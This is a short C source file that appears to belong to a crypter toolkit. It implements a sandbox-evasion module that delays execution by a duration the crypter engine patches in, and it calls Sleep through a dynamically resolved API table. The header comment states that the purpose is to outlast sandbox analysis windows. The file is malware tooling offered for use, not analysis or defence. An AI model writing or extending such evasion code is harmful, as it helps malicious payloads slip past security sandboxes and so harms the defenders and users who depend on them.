/**
 * evasion_sleep.c — Delayed execution
 *
 * Sleeps for a configurable number of seconds before proceeding.
 * Helps evade sandbox analysis that has a limited execution window.
 * The sleep duration is patched in by the crypter engine.
 */

#include <windows.h>
#include <stdint.h>

#include "api_resolve.h"

#ifdef EVASION_DELAYED_EXEC

/* CRYPTER_SLEEP_SECONDS_PLACEHOLDER */
static const uint32_t SLEEP_SECONDS = 0;

void evasion_sleep_init(void) {
    if (SLEEP_SECONDS > 0) {
        g_api.pSleep(SLEEP_SECONDS * 1000);
    }
}

#endif /* EVASION_DELAYED_EXEC */
